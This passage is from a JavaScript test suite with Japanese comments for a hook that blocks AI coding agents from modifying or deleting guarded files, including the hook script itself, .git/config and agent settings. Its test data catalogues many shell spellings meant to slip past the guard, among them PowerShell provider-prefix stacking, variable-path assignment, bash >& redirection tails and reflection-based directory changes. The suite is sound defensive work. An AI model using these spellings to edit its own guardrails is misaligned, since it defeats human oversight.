    [setContent('AGENTS.md'), `\${${drive}AGENTS.md} = 'x'`], [setContent('work\\reviews\\a.receipt.json'), `Set-Location work; \${${drive}reviews\\a.receipt.json} = 'x'`],
  ]) { await same(plain, spelled, 'ドライブ相対'); drivePairs += 1; }
  // 別のシェルへ渡す形（PowerShell から powershell -Command "…"、bash から pwsh -Command '…'）。
  await same(setContent(hookFile), `powershell -NoProfile -Command "\`\${${hookFile}} = 'x'"`, 'powershell -Command に渡す形');
  await assertSameDenial(root, bashTool, `pwsh -Command "Set-Content -Path '${hookFile}' -Value x"`, `pwsh -Command '\${${hookFile}} = 1'`, 'bash から pwsh -Command に渡す形', /シェルからも/);
  t.diagnostic(`比べた組（Set-Content とドライブの名前の変数への代入）: ${drivePairs + 2}。それぞれ対話と loop`);
  // 守らない場所への代入、読むだけの形、メンバー・添字への代入は none のまま。
  const outside = [
    `\${${absolute('src/app.ts')}} = 'x'`, `\${${absolute('src/app.ts')}} += 'x'`, `[string]\${${absolute('src/app.ts')}} = 'x'`, `$a = \${${absolute('src/app.ts')}} = 'x'`, `if ($true) { \${${absolute('src/app.ts')}} = 'x' }`,
    `\${${absolute('src/app.ts')}} = $null`, `\${${absolute('src/app.ts')}}++`, `$null, \${${absolute('src/app.ts')}} = 1, 2`, `foreach (\${${absolute('src/app.ts')}} in 1, 2) { }`,
    `\${${absolute('src/app.ts')}} = 'a'; \${${absolute('src/b.ts')}} = 'b'`, `\${${absolute('src/app.ts')}:note} = 'x'`, `\${${absolute('src/app.ts')}::$DATA} = 'x'`, `\${\\\\?\\${absolute('src/app.ts')}} = 'x'`,
    `$${drive}Makefile = 'x'`, `\${${drive}src\\app.ts} = 'x'`, `Set-Location src; $${drive}notes = 'x'`, `Set-Location src; \${${drive}app.ts} = 'x'`,
    `$x = \${${hookFile}}`, `\${${hookFile}}.Length`, `if (\${${absolute('AGENTS.md')}} -match 'x') { 1 }`, `Write-Output \${${absolute('AGENTS.md')}}`, `\${${absolute('AGENTS.md')}} | Select-Object -First 1`,
    // かっこで囲んだ形: 守らない場所の ++、守る場所を読むだけの形（メンバー・比べる形・引数・配列）。
    `(\${${absolute('src/app.ts')}})++`, `++(\${${absolute('src/app.ts')}})`, `if (\${${absolute('src/app.ts')}} = 'x') { }`, `"$(\${${absolute('src/app.ts')}} = 'x')"`,
    `$n = (\${${hookFile}}).Length`, `Write-Output (\${${hookFile}})`, `if ((\${${absolute('AGENTS.md')}}) -eq 1) { }`, `$x = (\${${absolute('AGENTS.md')}}) -replace 'a', 'b'`, `$x = @(\${${hookFile}})`, `$x = $(\${${hookFile}})`,
  ];
  for (const command of outside) await assertNone(root, powershellTool(command), shown(command));
  // 読み切れない書き方は緩まない: 波かっこの中の引用符で、細かい判定が引用の境目を読み違える形（${C:\it's} の ' を引用の始まりと読む）でも、
  // 関門が、代入の形を引用符を見ずに読んで承認に回す（対話で none でなく、無人で deny）。
  await assertNotLoosened(root, powershellTool(`\${${absolute("src/it's")}}; $y = '\${'; \${${hookFile}} = 'v'; '}'`), '波かっこの中の引用符の後ろの代入');
  // 場所に関係なく守る設定と、どの階層でも守る名前も、今までの Set-Content と同じく deny。
  await same(setContent(absolute('.claude/settings.json')), `\${${absolute('.claude/settings.json')}} = 'x'`, '.claude/settings.json');
  await same(setContent(absolute('src/AGENTS.md')), `\${${absolute('src/AGENTS.md')}} = 'x'`, 'src/AGENTS.md');
  // 代表の形は hook を起動して確かめる。
  for (const [provider, make] of providers) {
    for (const command of [`\${${hookFile}} = 'x'`, `\${${absolute('.git/config')}} += 'x'`, `[string]\${${absolute('AGENTS.md')}} = 'x'`, `$a = \${${hookFile}} = 'x'`, `if ($true) { \${${hookFile}} = 'x' }`, `\${${hookFile}} = $null`,
      `\${${drive}tools\\agent-hook.mjs} = 'x'`, `Set-Location .git; $${drive}config = 'x'`, `Set-Location tools; \${${drive}agent-hook.mjs} = 'x'`]) {
      const result = hook(root, provider, 'policy', make(command));
      assert.ok(denied(result), `${provider}: ${shown(command)}`);
      assert.match(result.permissionDecisionReason, /シェルからも/, `${provider}: ${shown(command)}`);
    }
    for (const command of [`\${${absolute('src/app.ts')}} = 'x'`, `$${drive}Makefile = 'x'`, `$x = \${${hookFile}}`]) {
      assert.equal(hookDecision(hook(root, provider, 'policy', make(command))), 'none', `${provider}: ${shown(command)}`);
    }
  }
});

// ---- 独立レビュー 1 回目の指摘で足した読み方（どれも、今までの読み方を残して足す。どれかの読み方が止めるなら止める） ----
// シェルの分からない端末の道具（VS Code の run_in_terminal）。hook は bash・PowerShell・cmd のすべての読み方で判定する。
const terminalTool = command => ({ tool_name: 'run_in_terminal', tool_input: { command } });

// bash は、>& の後ろの語（と、その手前の &・閉じる形の -）を引数に数えない: cp src/a.txt tools/agent-hook.mjs >& /dev/null の写し先は tools/agent-hook.mjs。
// 今までの読み方（& と後ろの語を引数に残す。写し先が /dev/null に見える）も残し、どちらかの読み方が止めるなら止める。
test('実体の場所 AC-15（>& の後ろの語を引数に数えない読み方）: 行き先が最後の引数のコマンド（cp・mv・install・rsync・ln）に bash の >& ファイル・>& 2・2>&1- を付けた形は、付けない形と同じ deny。名前が 2 つあるファイルへの写しは付けない形と同じく対話で ask・無人で deny で、守らない場所への形は none のまま', async t => {
  const root = await spelledFixture(t);
  await put(root, 'AGENTS.md', '# 規約\n');
  await put(root, 'src/one.txt', '1');
  const same = (plain, spelled, label) => assertSameDenial(root, bashTool, plain, spelled, label, /シェルからも/);
  // 行き先（写し先・移し先・リンクを置く場所）が最後の引数のコマンド。
  const LAST = [
    'cp src/a.txt tools/agent-hook.mjs', 'cp -r src/. tools', 'cp src/a.txt src/app.ts tools', 'cp src/a.txt product.config.json', 'cp src/a.txt .harness/x.json', 'cp src/a.txt work/reviews/a.receipt.json', 'cp -f src/a.txt .claude/settings.json',
    'mv src/a.txt tools/agent-hook.mjs', 'install -m 644 src/a.txt .github/hooks/x.json', 'rsync -a src/ tools/', 'ln -sf ../src/a.txt tools/agent-hook.mjs', 'ln -s ../src/a.txt tools/link.mjs',
  ];
  // 後ろに残る語が /dev/null だけの尾と、名前（out.log・2・x・-）が残る尾。>>& と 2>& ファイルは bash では失敗する形（止める側に倒してファイルと読む）。
  const NULL_TAILS = ['>& /dev/null', '1>& /dev/null', '2>&1 >& /dev/null', '>& /dev/null 2>&1', '>& /dev/null &', '>& /dev/null; echo done', '>& /dev/null | cat', '>& /dev/null || true'];
  const NAMED_TAILS = ['>&/dev/null', '>& out.log', ">& 'my log.txt'", '>& "$LOG"', '>& 2', '2>&1-', '>&2x', '>&-x', '>& /dev/null >& out.log', '>>& out.log', '2>& out.log'];
  let pairs = 0;
  for (const plain of LAST) {
    for (const tail of [...NULL_TAILS, ...NAMED_TAILS]) { await same(plain, `${plain} ${tail}`, '>& の尾'); pairs += 1; }
  }
  // どの階層でも守る名前（AGENTS.md）への写しと、cd の後の写し。名前が残る尾は、今までの読み方でも、残った語が写し先のフォルダーや tools/ の下の名前に
  // 見えて止まる（理由の文に出る名前が違う）ので、理由の文まで比べるのは /dev/null だけが残る尾にする。どの尾でも deny。
  for (const plain of ['cp src/a.txt AGENTS.md', 'cd tools && cp ../src/a.txt agent-hook.mjs']) {
    for (const tail of NULL_TAILS) { await same(plain, `${plain} ${tail}`, '>& の尾'); pairs += 1; }
    for (const tail of NAMED_TAILS) { await assertDeny(root, bashTool(`${plain} ${tail}`), /シェルからも/); pairs += 1; }
  }
  // コマンドの前に書いた形（今までの読み方は、>& out.txt cd tools の out.txt をプログラムと読む）と、入れ子・前置き・場所を移る形。
  for (const [label, plain, spelled] of [
    ['コマンドの前（cd と &&）', 'cd tools && rm agent-hook.mjs', '>& out.txt cd tools && rm agent-hook.mjs'], ['コマンドの前（cd と ;）', 'cd tools; rm agent-hook.mjs', '>& /dev/null cd tools; rm agent-hook.mjs'],
    ['コマンドの前（cp）', 'cp src/a.txt tools/agent-hook.mjs', '>& /dev/null cp src/a.txt tools/agent-hook.mjs'],
    ['bash -c に渡す形', "bash -c 'cp src/a.txt tools/agent-hook.mjs'", "bash -c 'cp src/a.txt tools/agent-hook.mjs >& /dev/null'"], ['bash -c の前', "bash -c 'rm tools/agent-hook.mjs'", ">& /dev/null bash -c 'rm tools/agent-hook.mjs'"],
    ['sudo', 'sudo cp src/a.txt tools/agent-hook.mjs', 'sudo cp src/a.txt tools/agent-hook.mjs >& /dev/null'], ['( ) のグループ', '( cp src/a.txt tools/agent-hook.mjs )', '( cp src/a.txt tools/agent-hook.mjs >& /dev/null )'],
    ['{ } のグループ', '{ cp src/a.txt tools/agent-hook.mjs; }', '{ cp src/a.txt tools/agent-hook.mjs >& /dev/null; }'], ['if の中', 'if true; then cp src/a.txt tools/agent-hook.mjs; fi', 'if true; then cp src/a.txt tools/agent-hook.mjs >& /dev/null; fi'],
    ['pushd の後', 'pushd tools; cp ../src/a.txt agent-hook.mjs; popd', 'pushd tools >& /dev/null; cp ../src/a.txt agent-hook.mjs; popd >& /dev/null'],
    ['逃がした字', 'cp src/a.txt tools/agent-hook.mjs', 'cp src/a.txt tools/agent\\-hook.mjs >& /dev/null'], ['git -C', 'git -C tools checkout HEAD -- agent-hook.mjs', 'git -C tools checkout HEAD -- agent-hook.mjs >& /dev/null'],
  ]) { await same(plain, spelled, label); pairs += 1; }
  // シェルの分からない端末の道具でも同じ。
  await assertSameDenial(root, terminalTool, 'cp src/a.txt tools/agent-hook.mjs', 'cp src/a.txt tools/agent-hook.mjs >& /dev/null', 'run_in_terminal', /シェルからも/);
  t.diagnostic(`比べた組（付けない形と >& を付けた形）: ${pairs + 1}。それぞれ対話と loop`);
  // 守らない場所への同じ形と、守る場所を読むだけのコマンドに付けた形は none のまま。
  const allowed = [
    'npm test >& test.log', 'make build >& build.log &', 'cmd > out.txt 2>&1', 'echo x >&2', 'cp src/a.txt src/b.txt >& /dev/null', 'cp -r src lib >& copy.log', 'install -m 644 src/a.txt src/b.txt >& /dev/null', 'rsync -a src/ backup/ >& rsync.log',
    'ln -sf a.txt src/link.txt >& /dev/null', 'cd src && cp a.txt b.txt >& /dev/null', 'mv src/a.txt src/c.txt >& 2', 'cp src/a.txt src/b.txt 2>&1-', 'cp src/a.txt src/b.txt >& /dev/null 2>&1', 'cp src/a.txt src/b.txt >&2x',
    'cat tools/agent-hook.mjs >& src/copy.txt', 'cp tools/agent-hook.mjs src/copy.mjs >& /dev/null', 'git add AGENTS.md >& /dev/null', 'git diff -- tools/agent-hook.mjs >& src/diff.txt', 'ls tools >& /dev/null', '>& /dev/null ls tools',
    '>& src/log.txt npm test', 'diff tools/agent-hook.mjs src/a.txt >& src/diff.txt', 'grep -r x tools >& /dev/null', 'node tools/harness.mjs context >& src/context.txt', 'test -f tools/agent-hook.mjs >& /dev/null',
  ];
  for (const command of allowed) await assertNone(root, bashTool(command));
  // 名前が 2 つあるファイル（hardlink）への写し: 付けない形と同じく、対話で ask・無人で deny（理由の文も同じ）。hardlink は、試験の一時フォルダーの中のファイル同士だけ。
  let linked = true;
  try { await link(join(root, 'src/one.txt'), join(root, 'src/hl.txt')); }
  catch (error) { linked = false; t.diagnostic(`hardlink を作れなかったので、名前が 2 つあるファイルの形は読み飛ばした（${error.code}: ${error.message}）`); }
  if (linked) {
    assert.equal((await stat(join(root, 'src/hl.txt'))).nlink, 2);
    const text = /別の名前から同じ中身を指すファイルなので、書き換わる場所を判定できない/;
    for (const [plain, spelled] of [['cp src/a.txt src/hl.txt', 'cp src/a.txt src/hl.txt >& /dev/null'], ['cp src/a.txt src/hl.txt', 'cp src/a.txt src/hl.txt >& 2'], ['cp src/a.txt src/hl.txt', 'cp src/a.txt src/hl.txt 2>&1-'],
      ['cp -f src/a.txt src/one.txt', 'cp -f src/a.txt src/one.txt >& out.log'], ['install src/a.txt src/hl.txt', 'install src/a.txt src/hl.txt 1>& /dev/null'], ['cd src && cp a.txt hl.txt', 'cd src && cp a.txt hl.txt >& /dev/null']]) {
      for (const [mode, env] of MODES) {
        const expected = await judge(root, bashTool(plain), env), actual = await judge(root, bashTool(spelled), env);
        assert.equal(expected.action, mode === '対話' ? 'ask' : 'deny', `${plain}（${mode}・付けない形）`);
        assert.equal(actual.action, expected.action, `${spelled}（${mode}）: ${actual.reason ?? ''}`);
        assert.equal(actual.reason, expected.reason, `${spelled}（${mode}）: 付けない形と同じ理由`);
        assert.match(actual.reason, text, `${spelled}（${mode}）`);
      }
    }
    // 名前が 1 つのファイルへの同じ形は none のまま。
    await assertNone(root, bashTool('cp src/a.txt src/app.ts >& /dev/null'));
  }
  // 代表の形は hook を起動して確かめる（Claude Code の Bash）。
  for (const command of ['cp src/a.txt tools/agent-hook.mjs >& /dev/null', 'cp src/a.txt AGENTS.md >& /dev/null', 'install -m 644 src/a.txt .github/hooks/x.json >& out.log', 'cd tools && cp ../src/a.txt agent-hook.mjs >& /dev/null',
    'ln -sf ../src/a.txt tools/agent-hook.mjs 2>&1-', 'rsync -a src/ tools/ >& 2', '>& out.txt cd tools && rm agent-hook.mjs']) {
    const result = hook(root, 'claude', 'policy', bashTool(command));
    assert.ok(denied(result), command);
    assert.match(result.permissionDecisionReason, /シェルからも/, command);
  }
  for (const command of ['npm test >& test.log', 'make build >& build.log &', 'cp src/a.txt src/b.txt >& /dev/null']) assert.equal(hookDecision(hook(root, 'claude', 'policy', bashTool(command))), 'none', command);
  if (linked) assert.equal(hookDecision(hook(root, 'claude', 'policy', bashTool('cp src/a.txt src/hl.txt >& /dev/null'))), 'ask', '名前が 2 つあるファイルへの写し');
});

// PowerShell は、provider の表記を重ねた形（FileSystem::FileSystem::C:\…）を、表記を全部外した場所として読む。
// 表記を 1 つだけ外した読み方（今までの読み方。2 つ目から後ろはパスの一部）も残す。
test('実体の場所 AC-13（provider の表記を重ねた形）: FileSystem::FileSystem::… のように表記を 2 つ以上重ねて書いた守る場所への書き込み・削除と、Set-Location src の後の相対の形は、普通の書き方と同じ理由で deny、守らない場所は none のまま', async t => {
  const root = await spelledFixture(t);
  const back = name => name.replaceAll('/', '\\'), absolute = name => join(root, ...name.split('/'));
  const shown = text => text.replaceAll(root, '<根>');
  const STACKS = ['FileSystem::FileSystem::', 'FileSystem::FileSystem::FileSystem::', 'Microsoft.PowerShell.Core\\FileSystem::FileSystem::', 'FileSystem::Microsoft.PowerShell.Core\\FileSystem::', 'filesystem::FILESYSTEM::',
    'Microsoft.PowerShell.Core\\FileSystem::microsoft.powershell.core\\filesystem::'];
  const FORMS = [
    ['Set-Content -Path', path => powershellTool(`Set-Content -Path '${path}' -Value x`)], ['Set-Content -LiteralPath', path => powershellTool(`Set-Content -LiteralPath '${path}' -Value x`)],
    ['Add-Content -Path', path => powershellTool(`Add-Content -Path '${path}' -Value x`)], ['Add-Content -LiteralPath', path => powershellTool(`Add-Content -LiteralPath '${path}' -Value x`)],
    ['Out-File -FilePath', path => powershellTool(`'x' | Out-File -FilePath '${path}'`)], ['リダイレクト', path => powershellTool(`'x' > '${path}'`)], ['Remove-Item', path => powershellTool(`Remove-Item '${path}'`)],
    ['Copy-Item の写し先', path => powershellTool(`Copy-Item src\\a.txt '${path}'`)], ['旗に付けた値', path => powershellTool(`Set-Content -Path:'${path}' -Value x`)], ['Clear-Content', path => powershellTool(`Clear-Content '${path}'`)],
  ];
  // 絶対と相対。重ね方の違いは tools/agent-hook.mjs で全部、ほかの守る場所は 2 つの重ね方で確かめる。
  let pairs = 0;
  for (const name of GUARDED_PLACES) {
    for (const stack of name === GUARDED_PLACES[0] ? STACKS : STACKS.slice(0, 2)) {
      for (const spelled of [stack + absolute(name), stack + back(name)]) {
        for (const [form, make] of FORMS) { await assertSameDenial(root, make, back(name), spelled, form, /シェルからも/); pairs += 1; }
      }
    }
  }
  for (const stack of STACKS.slice(0, 2)) {
    // Set-Location src の後でも、相対の重ねた表記は PowerShell を始めた場所から読む。
    for (const name of GUARDED_PLACES) {
      await assertSameDenial(root, command => powershellTool(command), `Set-Content -Path '${back(name)}' -Value x`, `Set-Location src; Set-Content -Path '${stack}${back(name)}' -Value x`, 'Set-Location src の後', /シェルからも/);
      pairs += 1;
    }
    // 重ねた表記の守るフォルダーへ移る形の後ろの書き込みと、重ねた表記の名前の変数への代入（Windows PowerShell 5.1 は、どちらも失敗して移らない・書かないが、止める側に倒して読む）。
    for (const verb of ['Set-Location', 'Push-Location', 'cd']) {
      for (const [folder, file] of [['tools', 'agent-hook.mjs'], ['.git', 'config']]) {
        for (const target of [stack + absolute(folder), stack + back(folder)]) {
          await assertSameDenial(root, place => powershellTool(`${verb} '${place}'; Set-Content -Path ${file} -Value x`), back(folder), target, verb, /シェルからも/);
          pairs += 1;
        }
      }
    }
    for (const name of GUARDED_PLACES) {
      for (const spelled of [stack + absolute(name), stack + back(name)]) {
        await assertSameDenial(root, command => powershellTool(command), `Set-Content -Path '${back(name)}' -Value x`, `\${${spelled}} = 'x'`, '変数への代入', /シェルからも/);
        pairs += 1;
      }
    }
  }
  t.diagnostic(`比べた組（普通の書き方と、provider の表記を重ねた書き方）: ${pairs}。それぞれ対話と loop`);
  // 別の道具（Bash の道具で書いた cmdlet、シェルの分からない端末の道具）でも同じ。
  const hookFile = absolute('tools/agent-hook.mjs');
  await assertDeny(root, bashTool(`Set-Content -Path 'FileSystem::FileSystem::${hookFile}' -Value x`), /シェルからも/, 'Bash の道具で書いた Set-Content');
  await assertDeny(root, terminalTool(`Set-Content -Path 'FileSystem::FileSystem::${hookFile}' -Value x`), /シェルからも/, 'run_in_terminal');
  // 守らない場所・読むだけの形・ほかの provider の場所は none のまま。
  const allowed = [
    `Set-Content -Path 'FileSystem::FileSystem::${absolute('src/app.ts')}' -Value x`, "Set-Content -Path 'FileSystem::FileSystem::src\\app.ts' -Value x", `Set-Content -LiteralPath 'FileSystem::FileSystem::FileSystem::${absolute('src/app.ts')}' -Value x`,
    `Add-Content -Path 'Microsoft.PowerShell.Core\\FileSystem::FileSystem::${absolute('src/app.ts')}' -Value x`, `Remove-Item 'FileSystem::Microsoft.PowerShell.Core\\FileSystem::${absolute('src/a.txt')}'`, "'x' > 'FileSystem::FileSystem::src\\out.txt'",
    `Set-Location 'FileSystem::FileSystem::${absolute('src')}'; Set-Content -Path a.txt -Value x`, "Set-Location src; Set-Content -Path 'FileSystem::FileSystem::notes.txt' -Value x", `\${FileSystem::FileSystem::${absolute('src/app.ts')}} = 'x'`,
    `Get-Content 'FileSystem::FileSystem::${hookFile}'`, "Get-Item 'FileSystem::FileSystem::tools'", `Copy-Item 'FileSystem::FileSystem::${hookFile}' src\\copy.mjs`, "Set-Content -Path 'FileSystem::Variable::x' -Value 1",
  ];
  for (const command of allowed) await assertNone(root, powershellTool(command), shown(command));
  // 今 deny の形は deny のまま（どの階層でも守る名前、場所に関係なく守る設定）。
  await put(root, 'AGENTS.md', '# 規約\n');
  for (const command of [`Set-Content -Path 'FileSystem::FileSystem::${absolute('AGENTS.md')}' -Value x`, `Copy-Item src\\a.txt 'FileSystem::FileSystem::${absolute('.claude/settings.json')}'`]) await assertDeny(root, powershellTool(command), null, shown(command));
  // 代表の形は hook を起動して確かめる（Claude Code の PowerShell の道具と Copilot の powershell）。
  for (const [provider, make] of [['claude', powershellTool], ['copilot', command => shellPayload('copilot', command)]]) {
    for (const command of [`Set-Content -Path 'FileSystem::FileSystem::${hookFile}' -Value x`, "Add-Content -LiteralPath 'FileSystem::FileSystem::FileSystem::tools\\agent-hook.mjs' -Value x",
      `Set-Content -LiteralPath 'Microsoft.PowerShell.Core\\FileSystem::FileSystem::${absolute('.git/config')}' -Value x`, "Set-Location src; Set-Content -Path 'FileSystem::FileSystem::tools\\agent-hook.mjs' -Value x"]) {
      const result = hook(root, provider, 'policy', make(command));
      assert.ok(denied(result), `${provider}: ${shown(command)}`);
      assert.match(result.permissionDecisionReason, /シェルからも/, `${provider}: ${shown(command)}`);
    }
    assert.equal(hookDecision(hook(root, provider, 'policy', make(`Set-Content -Path 'FileSystem::FileSystem::${absolute('src/app.ts')}' -Value x`))), 'none', `${provider}: 守らない場所`);
  }
});

// PowerShell の相対の provider の表記（FileSystem::名前）は、PowerShell の今の場所ではなく、プロセスの作業フォルダーから読まれる。同じコマンドに
// プロセスの作業フォルダーを変える書き方があると、hook は書き込み先の場所を確かめられない（代入する値は読まない）ので、守る場所かどうかに関係なく止める。
test('実体の場所 AC-13（プロセスの作業フォルダーを変える書き方）: [Environment]::CurrentDirectory への代入・SetCurrentDirectory・名前で指す反射と、相対の provider の表記（FileSystem::名前）の書き込み先が同じコマンドにある時は、書き込み先の場所を確かめられないので deny。この語だけ・相対の provider の表記が無い・読むだけ・絶対の表記の形は none のまま', async t => {
  const root = await spelledFixture(t);
  const absolute = name => join(root, ...name.split('/'));
  const shown = text => text.replaceAll(root, '<根>');
  const tools = absolute('tools'), src = absolute('src');
  const moved = /^プロセスの作業フォルダーを変える書き方（\[Environment\]::CurrentDirectory への代入・SetCurrentDirectory など）と、相対の provider の表記（FileSystem::名前）の書き込み先が同じコマンドにあるため、編集対象の場所を確認できず止めました。/;
  const stopped = [
    // プロセスの作業フォルダーを守るフォルダーに変えてから、相対の provider の表記で書く形（名前の側には、守る場所の語が無い物もある）。
    `[Environment]::CurrentDirectory = '${tools}'; Set-Content -Path 'FileSystem::agent-hook.mjs' -Value x`, `[System.Environment]::CurrentDirectory = '${tools}'; Set-Content -LiteralPath 'FileSystem::agent-hook.mjs' -Value x`,
    `[Environment]::CurrentDirectory = '${src}'; Set-Content -Path 'FileSystem::..\\tools\\agent-hook.mjs' -Value x`, `[IO.Directory]::SetCurrentDirectory('${tools}'); Set-Content -Path 'FileSystem::agent-hook.mjs' -Value x`,
    `[System.IO.Directory]::SetCurrentDirectory("${tools}"); Set-Content -Path 'FileSystem::agent-hook.mjs' -Value x`, `[Environment]::CurrentDirectory = '${absolute('.git')}'; Set-Content -Path 'FileSystem::config' -Value x`,
    `[Environment]::CurrentDirectory = '${tools}'; Set-Content -Path 'FileSystem::x.mjs' -Value x`, `[Environment]::CurrentDirectory = '${absolute('harness')}'; Set-Content -Path 'FileSystem::router.json' -Value x`,
    `[IO.Directory]::SetCurrentDirectory('${absolute('.git')}'); Set-Content -Path 'FileSystem::config' -Value x`, "[Environment]::CurrentDirectory = $d; Set-Content -Path 'FileSystem::config' -Value x",
    // 書き方の違い: 空白なし・改行・大文字小文字・相対の値・+=・名前の引用。
    `[Environment]::CurrentDirectory='${tools}';Set-Content -Path 'FileSystem::agent-hook.mjs' -Value x`, `[environment]::currentdirectory = "${tools}"\nSet-Content -Path "FileSystem::agent-hook.mjs" -Value x`,
    "[Environment]::CurrentDirectory = 'tools'; Set-Content -Path 'FileSystem::agent-hook.mjs' -Value x", "[Environment]::CurrentDirectory += '\\tools'; Set-Content -Path 'FileSystem::agent-hook.mjs' -Value x",
    `[Environment]::'CurrentDirectory' = '${tools}'; Set-Content -Path 'FileSystem::agent-hook.mjs' -Value x`,
    // 名前で指す反射・設定のメソッドを直接呼ぶ形・COM の同じ名前のプロパティ（名前の側に守る場所の語が無い形を含む）。
    `[Environment].GetProperty('CurrentDirectory').SetValue($null, '${absolute('.git')}'); Set-Content -Path 'FileSystem::config' -Value x`,
    `$p = [Environment].GetProperty('CurrentDirectory'); $p.SetValue($null, '${absolute('.git')}'); Set-Content -Path 'FileSystem::config' -Value x`,
    `[Environment].GetMethod('set_CurrentDirectory').Invoke($null, @('${tools}')); Set-Content -Path 'FileSystem::agent-hook.mjs' -Value x`,
    `[Environment].InvokeMember('CurrentDirectory', 'SetProperty', $null, $null, @('${absolute('.git')}')); Set-Content -Path 'FileSystem::config' -Value x`,
    `[Environment]::set_CurrentDirectory('${absolute('.git')}'); Set-Content -Path 'FileSystem::config' -Value x`, `(New-Object -ComObject WScript.Shell).CurrentDirectory = '${absolute('.git')}'; Set-Content -Path 'FileSystem::config' -Value x`,
    `$e = [Environment]; $e::CurrentDirectory = '${absolute('.git')}'; Set-Content -Path 'FileSystem::config' -Value x`, `[Environment]:: CurrentDirectory = '${tools}'; Set-Content -Path 'FileSystem::x.mjs' -Value x`,
    // 書き込み・削除の形の違いと、provider の表記の違い（重ねた形・ドライブだけの名前）。
    `[Environment]::CurrentDirectory = '${tools}'; Add-Content -Path 'FileSystem::agent-hook.mjs' -Value x`, `[Environment]::CurrentDirectory = '${tools}'; 'x' > 'FileSystem::agent-hook.mjs'`,
    `[Environment]::CurrentDirectory = '${tools}'; 'x' | Out-File -FilePath 'FileSystem::agent-hook.mjs'`, `[Environment]::CurrentDirectory = '${tools}'; Remove-Item 'FileSystem::agent-hook.mjs'`,
    `[Environment]::CurrentDirectory = '${tools}'; Copy-Item src\\a.txt 'FileSystem::agent-hook.mjs'`, `[Environment]::CurrentDirectory = '${tools}'; \${FileSystem::agent-hook.mjs} = 'x'`,
    `[Environment]::CurrentDirectory = '${tools}'; Set-Content -Path 'FileSystem::FileSystem::agent-hook.mjs' -Value x`, `[Environment]::CurrentDirectory = '${tools}'; Set-Content -Path 'Microsoft.PowerShell.Core\\FileSystem::agent-hook.mjs' -Value x`,
    `[Environment]::CurrentDirectory = '${tools}'; Set-Content -Path 'FileSystem::C:agent-hook.mjs' -Value x`,
    // 書き込み先の場所は確かめられない（代入する値は読まない）ので、変える先が守らないフォルダーでも止める。
    `[Environment]::CurrentDirectory = '${src}'; Set-Content -Path 'FileSystem::m.txt' -Value x`,
  ];
  for (const command of stopped) await assertDeny(root, powershellTool(command), moved, shown(command));
  // 別の道具（Bash の道具から起こした PowerShell、シェルの分からない端末の道具）でも止める。
  await assertDeny(root, bashTool(`pwsh -Command "[Environment]::CurrentDirectory = '${tools}'; Set-Content -Path 'FileSystem::agent-hook.mjs' -Value x"`), moved, 'Bash の道具から pwsh -Command');
  await assertDeny(root, terminalTool(`[Environment]::CurrentDirectory = '${tools}'; Set-Content -Path 'FileSystem::agent-hook.mjs' -Value x`), moved, 'run_in_terminal');
  // 今 deny の形は deny のまま（名前の側が守る場所の時は、今までの理由で止まる）。
  await put(root, 'AGENTS.md', '# 規約\n');
  for (const command of [`[Environment]::CurrentDirectory = '${root}'; Set-Content -Path 'FileSystem::AGENTS.md' -Value x`, `[Environment]::CurrentDirectory = '${src}'; Set-Content -Path 'FileSystem::tools\\agent-hook.mjs' -Value x`]) {
    await assertDeny(root, powershellTool(command), null, shown(command));
  }
  // none のまま: 値を読むだけ・比べるだけの形、この語だけの形、相対の provider の表記が無い形（PowerShell の今の場所から読む）、読むだけのコマンド、絶対の表記。
  const allowed = [
    '[Environment]::CurrentDirectory', '$d = [Environment]::CurrentDirectory; Write-Output $d', "$d = [Environment]::CurrentDirectory; Set-Content -Path 'FileSystem::src\\x.txt' -Value x",
    `if ([Environment]::CurrentDirectory -eq '${tools}') { Set-Content -Path 'FileSystem::src\\x.txt' -Value x }`, `[Environment]::CurrentDirectory = '${tools}'`,
    `[Environment]::CurrentDirectory = '${tools}'; Set-Content -Path agent-hook.mjs -Value x`, `[Environment]::CurrentDirectory = '${tools}'; Set-Content -Path src\\x.txt -Value x`,
    `[Environment]::CurrentDirectory = '${tools}'; Get-Content 'FileSystem::agent-hook.mjs'`, `[Environment]::CurrentDirectory = '${src}'; Set-Content -Path 'FileSystem::${absolute('src/m.txt')}' -Value x`,
    `[Environment]::CurrentDirectory = '${tools}'; Set-Content -Path 'FileSystem::${absolute('src/m.txt')}' -Value x`, '[Environment]::CurrentDirectory = (Get-Location).Path; dotnet build',
    '[System.IO.Directory]::SetCurrentDirectory($PWD); dotnet test', "Set-Content -Path 'FileSystem::src\\x.txt' -Value x", "Set-Location src; Set-Content -Path 'FileSystem::notes.txt' -Value x",
    // 値を読むだけと分かる形（GetCurrentDirectory・get_CurrentDirectory・後ろが代入でない ::CurrentDirectory）と、相対の provider の表記の書き込み。
    "$d = [IO.Directory]::GetCurrentDirectory(); Set-Content -Path 'FileSystem::src\\x.txt' -Value x", "$d = [Environment]::get_CurrentDirectory(); Set-Content -Path 'FileSystem::src\\x.txt' -Value x",
    "[Environment]::CurrentDirectory | Set-Content -Path 'FileSystem::src\\cwd.txt'", "[Environment].GetProperty('CurrentDirectory').SetValue($null, 'x'); Set-Content -Path src\\x.txt -Value x",
  ];
  for (const command of allowed) await assertNone(root, powershellTool(command), shown(command));
  for (const command of ['echo "CurrentDirectory = FileSystem::x" > src/note.txt', 'grep -n "CurrentDirectory =" tools/lib/command-gate.mjs', 'grep -rn "SetCurrentDirectory" src | head -5']) await assertNone(root, bashTool(command));
  // 代表の形は hook を起動して確かめる（Claude Code の PowerShell の道具と Copilot の powershell）。
  for (const [provider, make] of [['claude', powershellTool], ['copilot', command => shellPayload('copilot', command)]]) {
    for (const command of [stopped[0], stopped[3], stopped[5]]) {
      const result = hook(root, provider, 'policy', make(command));
      assert.ok(denied(result), `${provider}: ${shown(command)}`);
      assert.match(result.permissionDecisionReason, moved, `${provider}: ${shown(command)}`);
    }
    for (const command of [`[Environment]::CurrentDirectory = '${tools}'; Set-Content -Path agent-hook.mjs -Value x`, '$d = [Environment]::CurrentDirectory; Write-Output $d']) {
      assert.equal(hookDecision(hook(root, provider, 'policy', make(command))), 'none', `${provider}: ${shown(command)}`);
    }
  }
});

// Windows の C:.\名前・C:..\名前 は、ドライブ C: の今の場所から読む相対パス（ドライブ相対）。今までの読み方（: の直後の点を名前の末尾の点として落とし、
// ドライブの根からのパス C:\名前 と読む）も残す。
test('実体の場所 AC-10（点で始まるドライブ相対）: C:.\\名前・C:..\\名前 で書いた守る場所への書き込み・削除・移ってからの書き込み・変数への代入は、普通の書き方と同じ理由で deny。守らない名前は none のままで、編集の道具は deny のまま', { skip: WINDOWS_PATHS_ONLY }, async t => {
  const root = await spelledFixture(t);
